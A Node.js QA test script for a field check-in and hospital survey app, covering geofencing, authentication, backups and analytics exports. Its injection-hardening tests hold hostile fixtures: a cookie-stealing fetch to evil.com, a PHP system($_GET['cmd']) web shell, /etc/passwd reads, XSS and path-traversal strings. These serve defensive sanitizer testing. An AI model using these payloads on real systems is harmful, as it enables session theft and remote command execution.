const assert = require("node:assert/strict");
const { execFileSync } = require("node:child_process");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");

const projectRoot = path.resolve(__dirname, "..");
const outDir = fs.mkdtempSync(path.join("/tmp", "field-checkin-qa-"));

try {
  const tscBin = require.resolve("typescript/bin/tsc");
  execFileSync(
    process.execPath,
    [
      tscBin,
      path.join(projectRoot, "lib/geo.ts"),
      path.join(projectRoot, "lib/auth.ts"),
      path.join(projectRoot, "lib/survey-templates.ts"),
      path.join(projectRoot, "lib/backup-utils.ts"),
      path.join(projectRoot, "lib/query-perf.ts"),
      path.join(projectRoot, "lib/analytics-xlsx.ts"),
      "--outDir",
      outDir,
      "--module",
      "commonjs",
      "--target",
      "es2020",
      "--moduleResolution",
      "node",
      "--esModuleInterop",
      "--skipLibCheck",
    ],
    { stdio: "inherit" }
  );

  const {
    isValidCoordinates,
    calculateDistanceMeters,
    isPointInPolygon,
    evaluateGeofence,
    evaluateGpsTelemetry,
    formatDistance,
  } = require(path.join(outDir, "geo.js"));
  const {
    ADMIN_INACTIVITY_TTL_SECONDS,
    BA_SHIFT_TTL_SECONDS,
    hashPassword,
    isHashedPassword,
    verifyPassword,
    createSessionToken,
    verifySessionToken,
    checkRateLimit,
    resetRateLimit,
    computeSha256Hex,
    isValidSelfieDataUrl,
    sanitizeInputText,
    sanitizeKeyValueMap,
    sanitizeHexColor,
    sanitizeCampaignForPublic,
  } = require(path.join(outDir, "auth.js"));
  const {
    DEFAULT_HOSPITAL_QUESTIONS,
    extractBrandPrefix,
    generateRespondentDigits,
    deriveDigitsFromRequestId,
    extractValidatedDigitsFromId,
    sanitizeClientRequestId,
    generateClientRequestId,
    generateRespondentId,
    findDuplicateUniqueSurveyAnswer,
  } = require(path.join(outDir, "survey-templates.js"));
  const {
    buildBackupObjectKey,
    serializeAndCompressBackup,
    verifyCronSecret,
    parseServiceAccountJson,
    sanitizeCheckInsForBackup,
  } = require(path.join(outDir, "backup-utils.js"));
  const {
    enumerateDateRange,
    stripHeavyCheckInFields,
    InMemoryTtlCache,
    filterAndPaginateSurveys,
    aggregateSurveyAnalytics,
  } = require(path.join(outDir, "query-perf.js"));
  const {
    buildFieldAnalyticsReportModel,
    buildFieldAnalyticsWorkbookXlsx,
    colLetter,
  } = require(path.join(outDir, "analytics-xlsx.js"));
  const zlib = require("node:zlib");

  const results = [];

  function test(suite, name, fn) {
    try {
      fn();
      results.push({ suite, name, passed: true });
    } catch (err) {
      results.push({ suite, name, passed: false, error: err?.message || String(err) });
    }
  }

  // ── 1. GEOFENCE & COORDINATE QA ──
  test("Geofence", "Rejects invalid, NaN, out-of-range, and Null Island (0,0) coordinates", () => {
    assert.equal(isValidCoordinates(6.5244, 3.3792), true);
    assert.equal(isValidCoordinates(0, 0), false);
    assert.equal(isValidCoordinates(95, 3.3), false);
    assert.equal(isValidCoordinates(6.5, 190), false);
    assert.equal(isValidCoordinates(NaN, 3.3), false);
    assert.equal(isValidCoordinates(undefined, 3.3), false);
  });

  test("Geofence", "Calculates Haversine distance accurately", () => {
    const store = { latitude: 6.5702, longitude: 3.3496 };
    assert.equal(calculateDistanceMeters(store, store), 0);

    const near = calculateDistanceMeters({ latitude: 6.57035, longitude: 3.34972 }, store);
    assert.ok(near >= 15 && near <= 30, `Expected 15-30m, got ${near}m`);

    const far = calculateDistanceMeters({ latitude: 6.5757, longitude: 3.3544 }, store);
    assert.ok(far >= 700 && far <= 900, `Expected 700-900m, got ${far}m`);
  });

  test("Geofence", "Fails closed when store coordinates are missing/uncalibrated", () => {
    const res = evaluateGeofence(
      { latitude: 6.5702, longitude: 3.3496, accuracy: 10 },
      { latitude: NaN, longitude: NaN },
      200
    );
    assert.equal(res.inside, false);
    assert.equal(res.status, "out_of_bounds");
  });

  test("Geofence", "Rejects weak/coarse GPS fixes with accuracy > 150m", () => {
    const store = { latitude: 6.5702, longitude: 3.3496 };
    const res = evaluateGeofence(
      { latitude: 6.5702, longitude: 3.3496, accuracy: 220 },
      store,
      200
    );
    assert.equal(res.inside, false);
    assert.equal(res.status, "out_of_bounds");
    assert.match(res.message, /too weak/i);
  });

  test("Geofence", "Verifies on-site fix within radius", () => {
    const store = { latitude: 6.5702, longitude: 3.3496 };
    const res = evaluateGeofence(
      { latitude: 6.57035, longitude: 3.34972, accuracy: 12 },
      store,
      200
    );
    assert.equal(res.inside, true);
    assert.equal(res.status, "verified");
  });

  test("Geofence", "Marks bounded indoor drift (<= 50m beyond fence) as 'drift' and caps tolerance at 50m", () => {
    const store = { latitude: 6.5702, longitude: 3.3496 };
    const driftRes = evaluateGeofence(
      { latitude: 6.57227, longitude: 3.3496, accuracy: 40 },
      store,
      200
    );
    assert.equal(driftRes.inside, true);
    assert.equal(driftRes.status, "drift");

    const cappedRes = evaluateGeofence(
      { latitude: 6.57272, longitude: 3.3496, accuracy: 120 },
      store,
      200
    );
    assert.equal(cappedRes.inside, false);
    assert.equal(cappedRes.status, "out_of_bounds");
  });

  test("Geofence", "Supports polygon cluster geofence boundaries", () => {
    const poly = [
      { lat: 6.5, lng: 3.3 },
      { lat: 6.5, lng: 3.4 },
      { lat: 6.6, lng: 3.4 },
      { lat: 6.6, lng: 3.3 },
    ];
    assert.equal(isPointInPolygon({ latitude: 6.55, longitude: 3.35 }, poly), true);
    assert.equal(isPointInPolygon({ latitude: 6.65, longitude: 3.35 }, poly), false);
  });

  test("Geofence", "Formats distances cleanly", () => {
    assert.equal(formatDistance(45), "45m");
    assert.equal(formatDistance(1250), "1.3km");
    assert.equal(formatDistance(-1), "N/A");
  });

  // ── 2. ANTI-SPOOFING TELEMETRY QA ──
  test("Anti-Spoofing", "Detects stale GPS fix, future timestamp, static mock coordinates, and teleport jumps", () => {
    const now = Date.now();
    const clean = evaluateGpsTelemetry({ latitude: 6.57, longitude: 3.35, accuracy: 15, timestamp: now });
    assert.equal(clean.spoofRisk, "low");
    assert.equal(clean.freshnessOk, true);

    const future = evaluateGpsTelemetry({ latitude: 6.57, longitude: 3.35, accuracy: 15, timestamp: now + 60_000 });
    assert.equal(future.spoofRisk, "high");
    assert.equal(future.freshnessOk, false);

    const staticSamples = [
      { latitude: 6.5702, longitude: 3.3496, accuracy: 10, timestamp: now - 10_000 },
      { latitude: 6.5702, longitude: 3.3496, accuracy: 10, timestamp: now - 5_000 },
      { latitude: 6.5702, longitude: 3.3496, accuracy: 10, timestamp: now },
    ];
    const staticEval = evaluateGpsTelemetry(staticSamples[2], staticSamples, false);
    assert.equal(staticEval.spoofRisk, "medium");

    const teleportSamples = [
      { latitude: 6.5702, longitude: 3.3496, accuracy: 10, timestamp: now - 5_000 },
      { latitude: 6.5702, longitude: 3.3496, accuracy: 10, timestamp: now - 2_000 },
      { latitude: 6.6202, longitude: 3.3496, accuracy: 10, timestamp: now },
    ];
    const teleportEval = evaluateGpsTelemetry(teleportSamples[2], teleportSamples, false);
    assert.equal(teleportEval.spoofRisk, "high");
  });

  // ── 3. AUTH, CRYPTO & SANITIZATION QA ──
  test("Auth", "PBKDF2 password hashing, verification, and idempotency", () => {
    const hash = hashPassword("MySecret@2026");
    assert.equal(isHashedPassword(hash), true);
    assert.equal(hashPassword(hash), hash);
    assert.equal(verifyPassword("MySecret@2026", hash), true);
    assert.equal(verifyPassword("WrongPass", hash), false);
    assert.equal(verifyPassword("1234", "1234"), true);
  });

  test("Auth", "HMAC-SHA256 session tokens reject tampering and expiration", () => {
    const token = createSessionToken(
      { role: "ba", username: "ba1", campaignId: "cussons", storeCode: "clinic-1" },
      3600
    );
    const decoded = verifySessionToken(token);
    assert.ok(decoded);
    assert.equal(decoded.role, "ba");
    assert.equal(decoded.storeCode, "clinic-1");

    const [payload, sig] = token.split(".");
    assert.equal(verifySessionToken(`${payload}.${sig}x`), null);

    const expired = createSessionToken({ role: "superadmin", username: "admin" }, -10);
    assert.equal(verifySessionToken(expired), null);

    // Role-based default inactivity TTL: 1 hour (3600s) for Superadmin/Supervisor, 12 hours (43200s) for BA
    const superToken = verifySessionToken(
      createSessionToken({ role: "superadmin", username: "admin" })
    );
    const supToken = verifySessionToken(
      createSessionToken({ role: "supervisor", username: "sup", campaignId: "molfix" })
    );
    const baDefaultToken = verifySessionToken(
      createSessionToken({ role: "ba", username: "ba1", campaignId: "molfix", storeCode: "s1" })
    );
    assert.equal(superToken.exp - superToken.iat, ADMIN_INACTIVITY_TTL_SECONDS);
    assert.equal(supToken.exp - supToken.iat, 3600);
    assert.equal(baDefaultToken.exp - baDefaultToken.iat, BA_SHIFT_TTL_SECONDS);
    assert.equal(baDefaultToken.exp - baDefaultToken.iat, 43200);
  });

  test("Auth", "Rate limiter blocks after max attempts and resets cleanly", () => {
    const key = "qa-test-key";
    resetRateLimit(key);
    for (let i = 0; i < 3; i++) {
      assert.equal(checkRateLimit(key, 3, 60_000).allowed, true);
    }
    assert.equal(checkRateLimit(key, 3, 60_000).allowed, false);
    resetRateLimit(key);
    assert.equal(checkRateLimit(key, 3, 60_000).allowed, true);
  });

  test("Auth", "sanitizeCampaignForPublic strips all admin and store secrets", () => {
    const sanitized = sanitizeCampaignForPublic({
      id: "pz-cussons",
      name: "PZ Cussons",
      adminUsername: "sup",
      adminPassword: "secret-admin-password",
      adminPin: "9999",
      stores: [
        {
          id: "hosp-1",
          name: "General Hospital",
          pin: "1234",
          baPassword: "hashed:password",
          baUsername: "ba1",
        },
      ],
    });
    assert.equal("adminPassword" in sanitized, false);
    assert.equal("adminPin" in sanitized, false);
    assert.equal("pin" in sanitized.stores[0], false);
    assert.equal("baPassword" in sanitized.stores[0], false);
    assert.equal(sanitized.stores[0].hasPin, true);
  });

  test("Auth", "computeSha256Hex returns valid 64-char SHA-256 hex digest", () => {
    const digest = computeSha256Hex("data:image/jpeg;base64,abc123");
    assert.equal(digest.length, 64);
    assert.match(digest, /^[0-9a-f]{64}$/);
  });

  // ── 4. HOSPITAL SURVEY TEMPLATE & BRAND RESPONDENT ID + IDEMPOTENCY QA ──
  test("Hospital Survey", "Default Cussons/Molfix hospital template has all 5 required questions", () => {
    assert.equal(DEFAULT_HOSPITAL_QUESTIONS.length, 5);
    assert.equal(DEFAULT_HOSPITAL_QUESTIONS[0].label, "MOTHER'S NAME");
    assert.equal(DEFAULT_HOSPITAL_QUESTIONS[1].label, "PHONE NO.");
    assert.equal(DEFAULT_HOSPITAL_QUESTIONS[2].label, "CLINIC");
    assert.deepEqual(DEFAULT_HOSPITAL_QUESTIONS[2].options, ["ANC", "IMC"]);
    assert.equal(DEFAULT_HOSPITAL_QUESTIONS[3].label, "HOSPITAL NAME");
    assert.equal(DEFAULT_HOSPITAL_QUESTIONS[3].autoFillStoreName, true);
    assert.equal(DEFAULT_HOSPITAL_QUESTIONS[4].type, "radio_consent");
    assert.equal(DEFAULT_HOSPITAL_QUESTIONS[4].options?.length, 2);
  });

  test("Respondent ID", "Extracts brand prefix from first word of brandName or campaign name", () => {
    assert.equal(extractBrandPrefix({ brandName: "Molfix Activation" }), "MOLFIX");
    assert.equal(
      extractBrandPrefix({ name: "PZ CUSSONS BABY HOSPITAL SAMPLING ACTIVATION" }),
      "PZ"
    );
    assert.equal(
      extractBrandPrefix({
        brandName: "Golden Morn",
        name: "Nestlé Golden Morn Activation",
      }),
      "GOLDEN"
    );
    assert.equal(extractBrandPrefix({ id: "cussons-baby-2026" }), "CUSSONS");
    assert.equal(extractBrandPrefix(null), "RESP");
  });

  test("Respondent ID", "Generates valid 6-digit brand-prefixed Respondent IDs (MOLFIX-xxxxxx, PZ-xxxxxx)", () => {
    const molfixId = generateRespondentId({ brandName: "Molfix Activation" });
    assert.match(molfixId, /^MOLFIX-\d{6}$/);

    const pzId = generateRespondentId(
      { name: "PZ Cussons Baby Hospital Sampling Activation" },
      "849201"
    );
    assert.equal(pzId, "PZ-849201");

    const preservedDigits = generateRespondentId(
      { brandName: "Molfix Activation" },
      "MOLFIX-518204"
    );
    assert.equal(preservedDigits, "MOLFIX-518204");
  });

  test("Respondent ID Security", "Neutralizes path traversal, XSS injection, and prefix spoofing in Respondent IDs", () => {
    // Attacker tries path traversal or Firestore collection injection
    assert.equal(extractValidatedDigitsFromId("../../campaigns/_admin_config_"), undefined);
    assert.equal(extractValidatedDigitsFromId("MOLFIX-123456/../../admin"), undefined);
    assert.equal(extractValidatedDigitsFromId("<script>alert(1)</script>"), undefined);
    assert.equal(extractValidatedDigitsFromId("MOLFIX-12345"), undefined); // < 6 digits rejected

    // Even if attacker sends a spoofed prefix ("HACKED-849201") or path traversal, server enforces authoritative campaign brand prefix
    const safeFromSpoofedPrefix = generateRespondentId(
      { brandName: "Molfix Activation" },
      "HACKED-849201"
    );
    assert.equal(safeFromSpoofedPrefix, "MOLFIX-849201");

    const safeFromTraversal = generateRespondentId(
      { name: "PZ Cussons Activation" },
      "../../campaigns/_admin_config_"
    );
    assert.match(safeFromTraversal, /^PZ-\d{6}$/);
  });

  test("Idempotency", "Validates clientRequestId and deterministically maps legacy offline IDs on retry", () => {
    const validReq = generateClientRequestId();
    assert.equal(sanitizeClientRequestId(validReq), validReq);
    assert.equal(sanitizeClientRequestId("../bad/path"), undefined);
    assert.equal(sanitizeClientRequestId("short"), undefined);

    // Legacy offline item id ("offline_1732600123456") deterministically maps to the exact same PZ-xxxxxx ID across retries
    const retry1 = generateRespondentId(
      { name: "PZ Cussons Activation" },
      "offline_1732600123456",
      "offline_1732600123456"
    );
    const retry2 = generateRespondentId(
      { name: "PZ Cussons Activation" },
      "offline_1732600123456",
      "offline_1732600123456"
    );
    assert.match(retry1, /^PZ-\d{6}$/);
    assert.equal(retry1, retry2);
  });

  test("Idempotency", "Enforces uniqueValue survey fields across respondents while allowing idempotent retries of the same respondent", () => {
    const questions = [
      { id: "mother_name", label: "MOTHER'S NAME", type: "text", required: true },
      {
        id: "phone_no",
        label: "PHONE NO.",
        type: "tel",
        numericOnly: true,
        uniqueValue: true,
      },
    ];
    const existingSurveys = [
      {
        id: "PZ-849201",
        clientRequestId: "req_first_mother_12345",
        respondentPhone: "08031234567",
        surveyAnswers: { mother_name: "Mrs. Ngozi Eze", phone_no: "0803 123 4567" },
      },
    ];

    // 1. Different respondent trying to reuse the same phone number -> flagged as duplicate
    const conflict = findDuplicateUniqueSurveyAnswer({
      questions,
      incomingAnswers: { mother_name: "Mrs. Bisi Ade", phone_no: "0803-123-4567" },
      incomingPhone: "08031234567",
      existingSurveys,
      currentRespondentId: "PZ-999111",
      currentClientRequestId: "req_second_mother_67890",
    });
    assert.ok(conflict);
    assert.equal(conflict.questionId, "phone_no");

    // 2. Idempotent retry of the EXACT SAME survey (matching clientRequestId or respondentId) -> allowed (null)
    const retryByReqId = findDuplicateUniqueSurveyAnswer({
      questions,
      incomingAnswers: { mother_name: "Mrs. Ngozi Eze", phone_no: "08031234567" },
      incomingPhone: "08031234567",
      existingSurveys,
      currentRespondentId: "PZ-111222",
      currentClientRequestId: "req_first_mother_12345",
    });
    assert.equal(retryByReqId, null);

    const retryByRespId = findDuplicateUniqueSurveyAnswer({
      questions,
      incomingAnswers: { mother_name: "Mrs. Ngozi Eze", phone_no: "08031234567" },
      incomingPhone: "08031234567",
      existingSurveys,
      currentRespondentId: "PZ-849201",
      currentClientRequestId: "req_different_id_99999",
    });
    assert.equal(retryByRespId, null);
  });

  // ── 5. DEVTOOLS / CONSOLE / NETWORK / PHP / XSS / NOSQL INJECTION HARDENING QA ──
  test("Injection Hardening", "Blocks SVG data-URI XSS, PHP payloads, and non-base64 strings in selfie photoUrl", () => {
    const validJpeg = "data:image/jpeg;base64," + "A".repeat(120);
    const validPng = "data:image/png;base64," + "B".repeat(120);
    assert.equal(isValidSelfieDataUrl(validJpeg), true);
    assert.equal(isValidSelfieDataUrl(validPng), true);

    // Reject SVG data-URIs (can execute embedded <script> or onload handlers)
    assert.equal(
      isValidSelfieDataUrl("data:image/svg+xml;base64," + "A".repeat(120)),
      false
    );
    assert.equal(
      isValidSelfieDataUrl("data:image/svg+xml;utf8,<svg onload=alert(1)></svg>"),
      false
    );
    // Reject PHP code injected inside data-URI
    assert.equal(
      isValidSelfieDataUrl("data:image/jpeg;base64,<?php system($_GET['cmd']); ?>" + "A".repeat(80)),
      false
    );
  });

  test("Injection Hardening", "Strips PHP tags, HTML/Script tags, javascript: URIs, and null bytes from text inputs", () => {
    assert.equal(
      sanitizeInputText("Mrs. Ngozi <?php system('cat /etc/passwd'); ?> Eze"),
      "Mrs. Ngozi  system('cat /etc/passwd');  Eze"
    );
    assert.equal(
      sanitizeInputText("<?= $admin_secret ?><script>fetch('https://evil.com?c='+document.cookie)</script>Hello"),
      "$admin_secret Hello"
    );
    assert.equal(
      sanitizeInputText("<img src=x onerror=alert(1)>javascript:alert(1)"),
      "img src=x onerror=alert(1)alert(1)"
    );
    assert.equal(sanitizeInputText("Clean\u0000Name\u0007"), "CleanName");
  });

  test("Injection Hardening", "Blocks Prototype Pollution, Firestore dot-path keys, and script payloads in surveyAnswers", () => {
    const maliciousPayload = JSON.parse(
      '{"__proto__":"polluted","constructor":"bad","__name__":"override","nested.path.inject":"bad","mother_name":"<?php echo 1; ?><script>evil()</script>Mrs. Ade"}'
    );
    const cleaned = sanitizeKeyValueMap(maliciousPayload);
    assert.ok(cleaned);
    assert.equal(Object.prototype.hasOwnProperty.call(cleaned, "__proto__"), false);
    assert.equal("constructor" in cleaned && Object.prototype.hasOwnProperty.call(cleaned, "constructor"), false);
    assert.equal("__name__" in cleaned, false);
    assert.equal("nested.path.inject" in cleaned, false);
    assert.equal(cleaned.mother_name, "echo 1; Mrs. Ade");
  });

  test("Injection Hardening", "Enforces strict hex colors to block CSS style injection", () => {
    assert.equal(sanitizeHexColor("#14B8A6"), "#14B8A6");
    assert.equal(
      sanitizeHexColor("red; background-image: url(javascript:alert(1))", "#14B8A6"),
      "#14B8A6"
    );
  });

  // ── 6. CLOUDFLARE R2 NIGHTLY BACKUP & CRON AUTH QA ──
  test("Backup Cron", "Builds date-partitioned R2 object keys and latest manifest key", () => {
    const fixedDate = new Date("2026-11-30T01:00:00.000Z");
    const keys = buildBackupObjectKey({ app: "field-checkin", mode: "full", date: fixedDate });
    assert.equal(
      keys.objectKey,
      "backups/field-checkin/2026-11-30/field-checkin-full-2026-11-30T01-00-00Z.json.gz"
    );
    assert.equal(keys.manifestKey, "backups/field-checkin/latest.json");
    assert.equal(keys.dateFolder, "2026-11-30");
  });

  test("Backup Cron", "Compresses snapshot to valid gzip JSON with SHA-256 checksum", () => {
    const sample = {
      schemaVersion: 1,
      app: "field-checkin",
      mode: "full",
      generatedAt: "2026-11-30T01:00:00.000Z",
      generatedAtMs: 1796000400000,
      includePhotos: true,
      counts: { campaigns: 1, checkins: 1, surveys: 1 },
      collections: {
        campaigns: [{ _docId: "molfix", name: "Molfix Activation" }],
        checkins: [{ _docId: "molfix__hosp1__2026-11-30", status: "verified" }],
        surveys: [{ _docId: "MOLFIX-849201", respondentName: "Mrs. Ade" }],
      },
    };
    const { gzipped, rawBytes, gzipBytes, sha256 } = serializeAndCompressBackup(sample);
    assert.ok(rawBytes > 0 && gzipBytes > 0);
    assert.match(sha256, /^[0-9a-f]{64}$/);
    const restored = JSON.parse(zlib.gunzipSync(gzipped).toString("utf8"));
    assert.equal(restored.collections.surveys[0]._docId, "MOLFIX-849201");
  });

  test("Backup Cron", "Enforces timing-safe CRON_SECRET verification and parses raw or base64 service accounts", () => {
    const secret = "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6";
    assert.equal(verifyCronSecret(`Bearer ${secret}`, secret), true);
    assert.equal(verifyCronSecret("Bearer wrong-secret", secret), false);
    assert.equal(verifyCronSecret(`Bearer ${secret}`, "short"), false);
    assert.equal(verifyCronSecret(null, secret), false);

    const rawSa = JSON.stringify({
      project_id: "demo-proj",
      client_email: "backup@demo-proj.iam.gserviceaccount.com",
      private_key: "-----BEGIN PRIVATE KEY-----\\nABC\\n-----END PRIVATE KEY-----\\n",
    });
    const parsedRaw = parseServiceAccountJson(rawSa);
    assert.ok(parsedRaw);
    assert.equal(parsedRaw.project_id, "demo-proj");
    assert.ok(parsedRaw.private_key.includes("\nABC\n"));

    const parsedB64 = parseServiceAccountJson(Buffer.from(rawSa, "utf8").toString("base64"));
    assert.ok(parsedB64);
    assert.equal(parsedB64.client_email, "backup@demo-proj.iam.gserviceaccount.com");

    const compact = sanitizeCheckInsForBackup(
      [{ _docId: "c1", photoUrl: "data:image/jpeg;base64,AAA", photoSha256: "abc123" }],
      false
    );
    assert.equal("photoUrl" in compact[0], false);
    assert.equal(compact[0].photoSha256, "abc123");
    assert.equal(compact[0].photoOmittedForSize, true);
  });

  // ── 7. DASHBOARD RANGE LOADING & QUERY PERFORMANCE QA ──
  test("Query Perf", "Enumerates inclusive YYYY-MM-DD date ranges without timezone drift and enforces maxDays", () => {
    const week = enumerateDateRange("2026-12-01", "2026-12-07", 31);
    assert.equal(week.length, 7);
    assert.equal(week[0], "2026-12-01");
    assert.equal(week[6], "2026-12-07");

    const crossMonth = enumerateDateRange("2026-11-29", "2026-12-02", 31);
    assert.deepEqual(crossMonth, ["2026-11-29", "2026-11-30", "2026-12-01", "2026-12-02"]);

    assert.deepEqual(enumerateDateRange("2026-12-10", "2026-12-01", 31), []);
    assert.deepEqual(enumerateDateRange("2026-01-01", "2026-03-01", 31), []);
  });

  test("Query Perf", "Strips heavy base64 photoUrl and breadcrumbs while preserving hasPhoto flag", () => {
    const stripped = stripHeavyCheckInFields({
      id: "chk-1",
      campaignId: "molfix",
      storeCode: "hosp-1",
      storeName: "General Hospital",
      baName: "Amina",
      baPhone: "0803",
      shiftDate: "2026-12-25",
      checkInTime: "2026-12-25T08:00:00.000Z",
      checkInLat: 6.5,
      checkInLng: 3.3,
      targetLat: 6.5,
      targetLng: 3.3,
      distanceMeters: 12,
      status: "verified",
      photoUrl: "data:image/jpeg;base64," + "A".repeat(2000),
      breadcrumbs: [{ timestamp: 1, lat: 6.5, lng: 3.3, distanceMeters: 12, inside: true }],
      createdAt: 1,
      updatedAt: 1,
    });
    assert.equal("photoUrl" in stripped, false);
    assert.equal("breadcrumbs" in stripped, false);
    assert.equal(stripped.hasPhoto, true);

    const noPhoto = stripHeavyCheckInFields({
      ...stripped,
      hasPhoto: undefined,
    });
    assert.equal(noPhoto.hasPhoto, false);
  });

  test("Query Perf", "InMemoryTtlCache caches values, invalidates by prefix, and expires entries", () => {
    const cache = new InMemoryTtlCache(10);
    cache.set("molfix::2026-12-01::2026-12-07", [1, 2, 3], 10_000);
    cache.set("pz::2026-12-01::2026-12-07", [4, 5], 10_000);
    assert.deepEqual(cache.get("molfix::2026-12-01::2026-12-07"), [1, 2, 3]);

    cache.invalidatePrefix("molfix::");
    assert.equal(cache.get("molfix::2026-12-01::2026-12-07"), undefined);
    assert.deepEqual(cache.get("pz::2026-12-01::2026-12-07"), [4, 5]);

    cache.set("expired-key", [9], -5);
    assert.equal(cache.get("expired-key"), undefined);
  });

  test("Query Perf", "Server-side survey pagination filters by BA/State/query and slices exact pages", () => {
    const mockStores = [
      { id: "n11", storeCode: "n11", name: "Nurse11", state: "Lagos" },
      { id: "n12", storeCode: "n12", name: "Nurse12", state: "Ogun" },
    ];
    const mockSurveys = Array.from({ length: 25 }, (_, i) => ({
      id: `MOLFIX-${100000 + i}`,
      campaignId: "molfix",
      checkInId: "chk-1",
      storeCode: i % 2 === 0 ? "n11" : "n12",
      storeName: i % 2 === 0 ? "Nurse11" : "Nurse12",
      baName: i % 2 === 0 ? "Busayo" : "Victoria",
      shiftDate: "2026-12-25",
      surveyType: "hospital",
      respondentName: `Mother ${i + 1}`,
      respondentPhone: `080300000${String(i).padStart(2, "0")}`,
      marketingConsent: i < 20,
      createdAt: 1000 + i,
    }));

    const page2 = filterAndPaginateSurveys({
      surveys: mockSurveys,
      stores: mockStores,
      page: 2,
      limit: 10,
    });
    assert.equal(page2.totalCount, 25);
    assert.equal(page2.totalPages, 3);
    assert.equal(page2.page, 2);
    assert.equal(page2.items.length, 10);
    assert.equal(page2.items[0].id, "MOLFIX-100010");

    const lagosOnly = filterAndPaginateSurveys({
      surveys: mockSurveys,
      stores: mockStores,
      stateFilter: "Lagos",
      page: 1,
      limit: 50,
    });
    assert.equal(lagosOnly.totalCount, 13);
  });

  test("Query Perf", "Server-side Visual Analytics aggregates KPIs, consent %, and Donut charts accurately", () => {
    const mockStores = [
      { id: "n11", storeCode: "n11", name: "Nurse11", state: "Lagos" },
      { id: "n12", storeCode: "n12", name: "Nurse12", state: "Ogun" },
    ];
    const mockSurveys = [
      {
        id: "MOLFIX-100001",
        campaignId: "molfix",
        checkInId: "chk-1",
        storeCode: "n11",
        storeName: "Nurse11",
        baName: "Busayo",
        shiftDate: "2026-12-25",
        surveyType: "hospital",
        respondentName: "Mother A",
        respondentPhone: "08031111111",
        clinicType: "ANC",
        marketingConsent: true,
        createdAt: 1000,
      },
      {
        id: "MOLFIX-100002",
        campaignId: "molfix",
        checkInId: "chk-2",
        storeCode: "n12",
        storeName: "Nurse12",
        baName: "Victoria",
        shiftDate: "2026-12-25",
        surveyType: "hospital",
        respondentName: "Mother B",
        respondentPhone: "08032222222",
        clinicType: "IMC",
        marketingConsent: false,
        createdAt: 1001,
      },
    ];

    const stats = aggregateSurveyAnalytics({
      surveys: mockSurveys,
      activationType: "hospital",
      stores: mockStores,
    });
    assert.equal(stats.totalRespondents, 2);
    assert.equal(stats.activeLocationsCount, 2);
    assert.equal(stats.activeBasCount, 2);
    assert.equal(stats.consentRatePct, 50);
    assert.ok(stats.charts.some((c) => c.id === "_by_store" && c.data.length === 2));
    assert.ok(stats.charts.some((c) => c.id === "_by_ba" && c.data.length === 2));

    const sliced = aggregateSurveyAnalytics({
      surveys: mockSurveys,
      activationType: "hospital",
      stores: mockStores,
      selectedBas: ["Busayo"],
    });
    assert.equal(sliced.totalRespondents, 1);
    assert.equal(sliced.consentRatePct, 100);
  });

  // ── 8. EXECUTIVE EXCEL (.XLSX + NATIVE CHARTS) & PDF REPORT MODEL QA ──
  test("Executive Export", "Builds 4-tab native OpenXML .xlsx workbook with valid ZIP header, charts, and Attendance Matrix", () => {
    assert.equal(colLetter(1), "A");
    assert.equal(colLetter(27), "AA");

    const report = buildFieldAnalyticsReportModel({
      campaign: {
        id: "molfix-sampling",
        name: "Molfix Hospital Sampling",
        brandName: "Molfix",
        activationType: "hospital",
        stores: [
          { id: "n11", storeCode: "n11", name: "Nurse11 Hospital", state: "Lagos", baName: "Busayo" },
          { id: "n12", storeCode: "n12", name: "Nurse12 Clinic", state: "Ogun", baName: "Victoria" },
        ],
      },
      checkIns: [
        {
          id: "chk-1",
          campaignId: "molfix-sampling",
          storeCode: "n11",
          storeName: "Nurse11 Hospital",
          baName: "Busayo",
          baPhone: "0803",
          shiftDate: "2026-12-24",
          checkInTime: "2026-12-24T08:00:00.000Z",
          checkInLat: 6.5,
          checkInLng: 3.3,
          targetLat: 6.5,
          targetLng: 3.3,
          distanceMeters: 10,
          status: "verified",
          hoursWorked: 7.5,
          samplesLogged: 2,
          createdAt: 1,
          updatedAt: 1,
        },
      ],
      surveys: [
        {
          id: "MOLFIX-100001",
          campaignId: "molfix-sampling",
          checkInId: "chk-1",
          storeCode: "n11",
          storeName: "Nurse11 Hospital",
          baName: "Busayo",
          shiftDate: "2026-12-24",
          surveyType: "hospital",
          respondentName: "Mrs. Ade",
          respondentPhone: "08031111111",
          clinicType: "ANC",
          marketingConsent: true,
          createdAt: 1000,
        },
        {
          id: "MOLFIX-100002",
          campaignId: "molfix-sampling",
          checkInId: "chk-1",
          storeCode: "n11",
          storeName: "Nurse11 Hospital",
          baName: "Busayo",
          shiftDate: "2026-12-25",
          surveyType: "hospital",
          respondentName: "Mrs. Eze",
          respondentPhone: "08032222222",
          clinicType: "IMC",
          marketingConsent: false,
          createdAt: 2000,
        },
      ],
      startDate: "2026-12-24",
      endDate: "2026-12-25",
    });

    assert.equal(report.totals.totalRespondents, 2);
    assert.equal(report.totals.verifiedShifts, 1);
    assert.equal(report.states.length, 2);
    assert.equal(report.venues.length, 2);
    assert.deepEqual(report.dateColumns, ["2026-12-24", "2026-12-25"]);
    assert.equal(report.venues[0].perDateStatus["2026-12-24"], "1");
    assert.equal(report.venues[0].perDateStatus["2026-12-25"], "0");

    const xlsxBuf = buildFieldAnalyticsWorkbookXlsx(report);
    assert.ok(Buffer.isBuffer(xlsxBuf));
    assert.ok(xlsxBuf.byteLength > 2000, `Expected >2KB xlsx, got ${xlsxBuf.byteLength}`);
    // ZIP magic bytes: PK\x03\x04
    assert.equal(xlsxBuf[0], 0x50);
    assert.equal(xlsxBuf[1], 0x4b);
    assert.equal(xlsxBuf[2], 0x03);
    assert.equal(xlsxBuf[3], 0x04);
    // Contains all 4 worksheets + chart XML entries
    const ascii = xlsxBuf.toString("latin1");
    assert.ok(ascii.includes("xl/worksheets/sheet1.xml"));
    assert.ok(ascii.includes("xl/worksheets/sheet4.xml"));
    assert.ok(ascii.includes("xl/charts/chart1.xml"));
    assert.ok(ascii.includes("xl/drawings/drawing1.xml"));
  });

  const passed = results.filter((r) => r.passed).length;
  const failed = results.filter((r) => !r.passed);
  console.log(`QA_SUMMARY: ${passed}/${results.length} PASSED, ${failed.length} FAILED`);
  for (const r of results) {
    console.log(
      `${r.passed ? "PASS" : "FAIL"} [${r.suite}] ${r.name}${r.error ? ` -> ${r.error}` : ""}`
    );
  }
  if (failed.length > 0) process.exitCode = 1;
} finally {
  fs.rmSync(outDir, { recursive: true, force: true });
}
